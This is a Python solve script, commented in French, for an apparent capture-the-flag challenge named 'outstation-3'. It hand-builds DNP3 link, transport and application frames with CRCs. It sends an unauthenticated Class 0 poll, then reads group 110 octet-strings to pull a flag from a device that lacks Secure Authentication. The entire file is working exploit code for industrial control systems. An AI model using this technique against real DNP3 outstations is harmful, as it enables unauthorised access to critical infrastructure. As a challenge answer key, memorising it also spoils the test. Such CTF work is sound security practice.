#!/usr/bin/env python3
# Exploit de référence — outstation-3. Créé par Espilon.
#   python3 solve/solve.py <host> <port>
#
# Chemin voulu :
#   1. Monter la pile DNP3 en stdlib pur (liaison + CRC-DNP par bloc, transport,
#      application), aucune dépendance tierce.
#   2. Poll Class 0 (READ g60 v1 qual 0x06) : le device répond SANS
#      authentification -> preuve de l'absence de Secure Authentication.
#   3. Lecture ciblée du point constructeur : READ g110 v0 qual 0x06 (« tous les
#      octet-strings »), hors Class 0 -> renvoie le point index 100.
#   4. Reconstituer l'octet-string -> ASCII -> ESPILON{...}.
import re
import socket
import struct
import sys

OUTSTATION_ADDR = 3
MASTER_ADDR = 1


def crc_dnp(data):
    crc = 0x0000
    for b in data:
        crc ^= b
        for _ in range(8):
            crc = (crc >> 1) ^ 0xA6BC if (crc & 1) else (crc >> 1)
    return (~crc) & 0xFFFF


assert crc_dnp(b"123456789") == 0xEA82


def build_link_frame(ctrl, dest, src, userdata):
    length = 5 + len(userdata)
    header = bytes([0x05, 0x64, length & 0xFF, ctrl & 0xFF]) + \
        struct.pack("<HH", dest, src)
    out = bytearray(header)
    out += struct.pack("<H", crc_dnp(header))
    i = 0
    while i < len(userdata):
        block = userdata[i:i + 16]
        out += block + struct.pack("<H", crc_dnp(block))
        i += 16
    return bytes(out)


def build_read_request(app_seq, obj_headers):
    # Transport FIR+FIN seq0 ; Application READ (0x01).
    app = bytes([0xC0 | (app_seq & 0x0F), 0x01]) + obj_headers
    userdata = bytes([0xC0]) + app
    return build_link_frame(0xC4, OUTSTATION_ADDR, MASTER_ADDR, userdata)


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf += chunk
    return buf


def recv_link_frame(sock):
    """Lit une trame liaison, retire tous les CRCs, renvoie les données
    utilisateur (transport + application)."""
    start = recv_exact(sock, 2)
    if start != b"\x05\x64":
        return None
    rest = recv_exact(sock, 6)  # LEN, CTRL, DEST(2), SRC(2)
    if rest is None:
        return None
    length = rest[0]
    header = start + rest
    hdr_crc = recv_exact(sock, 2)
    if hdr_crc is None or struct.unpack("<H", hdr_crc)[0] != crc_dnp(header):
        return None
    userdata_len = length - 5
    data = bytearray()
    remaining = userdata_len
    while remaining > 0:
        take = min(16, remaining)
        block = recv_exact(sock, take)
        blk_crc = recv_exact(sock, 2)
        if block is None or blk_crc is None:
            return None
        data += block
        remaining -= take
    return bytes(data)


def app_payload(userdata):
    """Retire l'octet transport, renvoie la couche applicative."""
    return userdata[1:] if userdata else b""


def read(sock, obj_headers, seq):
    sock.sendall(build_read_request(seq, obj_headers))
    userdata = recv_link_frame(sock)
    if userdata is None:
        raise RuntimeError("pas de réponse liaison valide")
    return app_payload(userdata)


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 20000

    sock = socket.create_connection((host, port), timeout=10)
    sock.settimeout(5)

    # Étape 2 : poll Class 0 (READ g60 v1 qualifier 0x06) — prouve l'absence
    # d'authentification (une réponse 0x81 arrive sans enrôlement).
    class0 = read(sock, bytes([60, 1, 0x06]), seq=0)
    print(f"[*] Class 0 : app_func=0x{class0[1]:02x} IIN={class0[2]:02x}{class0[3]:02x} "
          f"({len(class0)} octets applicatifs) — servi sans auth")
    if re.search(rb"[A-Za-z0-9_]+\{[^}]*\}", class0):
        print("[!] anomalie : le flag est apparu dans un poll Class 0 (unintended)")

    # Étape 3 : lecture ciblée du groupe 110 (« tous les octet-strings »),
    # qualifier 0x06 — le seul point g110 est l'index 100, hors Class 0.
    resp = read(sock, bytes([110, 0, 0x06]), seq=1)
    sock.close()

    # Étape 4 : décoder l'objet g110 vN de la réponse.
    #   app_ctrl(1) func(1) IIN(2) | group(1) var(1) qual(1) start(1) stop(1) data
    flag = None
    if len(resp) >= 9 and resp[4] == 110:
        var = resp[5]            # variation = longueur de la chaîne
        data = resp[9:9 + var]
        flag = data.decode("ascii", errors="replace")
    else:
        # repli : chercher directement le motif dans la charge
        m = re.search(rb"[A-Za-z0-9_]+\{[^}]*\}", resp)
        if m:
            flag = m.group(0).decode()

    if flag:
        m = re.search(r"[A-Za-z0-9_]+\{[^}]*\}", flag)
        if m:
            print("[+] FLAG:", m.group(0))
            sys.exit(0)
    print("[-] flag non trouvé")
    sys.exit(1)


if __name__ == "__main__":
    main()
